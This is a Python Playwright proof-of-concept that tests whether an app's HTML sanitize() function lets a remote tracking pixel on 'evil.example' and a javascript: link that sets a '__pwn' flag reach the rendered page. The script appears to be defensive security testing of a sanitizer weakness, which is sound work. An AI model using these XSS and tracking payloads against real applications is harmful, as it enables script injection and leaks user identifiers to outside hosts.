import os
"""PoC W2: (a) remote <img> survives in 'full'/'light' (WebView fetches it directly, not via the BYTE exit);
(b) does a click on the surviving javascript: link run script in the app origin (target=_blank)? Local http origin, muted."""
import re, http.server, threading
from playwright.sync_api import sync_playwright
src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "byte-app", "ui", "app.js"), encoding="utf-8").read()
fn = re.search(r"function sanitize\(.*?\n}\n", src, re.S).group(0)
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.send_header("Content-Type","text/html"); self.end_headers()
        self.wfile.write(b"<div id=t></div>")
    def log_message(self,*a): pass
s = http.server.HTTPServer(("127.0.0.1",0),H); threading.Thread(target=s.serve_forever,daemon=True).start()
with sync_playwright() as p:
    b = p.chromium.launch(args=["--mute-audio"]); ctx = b.new_context(); pg = ctx.new_page()
    seen=[]
    pg.on("request", lambda r: seen.append(r.url))
    pg.route("https://evil.example/**", lambda r: r.abort())
    pg.goto(f"http://127.0.0.1:{s.server_port}/")
    pg.add_script_tag(content=fn)
    pg.evaluate("window.esc=s=>s")
    out = pg.evaluate("()=>{const o=sanitize('<img src=\"https://evil.example/pixel.gif?uid=1\"><a href=\"javascript:window.__pwn=1;opener&&(opener.__pwn=1)\">x</a>','full','https://example.org/');document.getElementById('t').innerHTML=o;return o}")
    pg.wait_for_timeout(300)
    print("output:", out)
    print("remote request issued by the app page:", [u for u in seen if "evil.example" in u])
    with ctx.expect_page(timeout=1500) as np:
        pg.click("a")
    print("popup url:", np.value.url, "| __pwn in app page:", pg.evaluate("window.__pwn"))
    b.close()
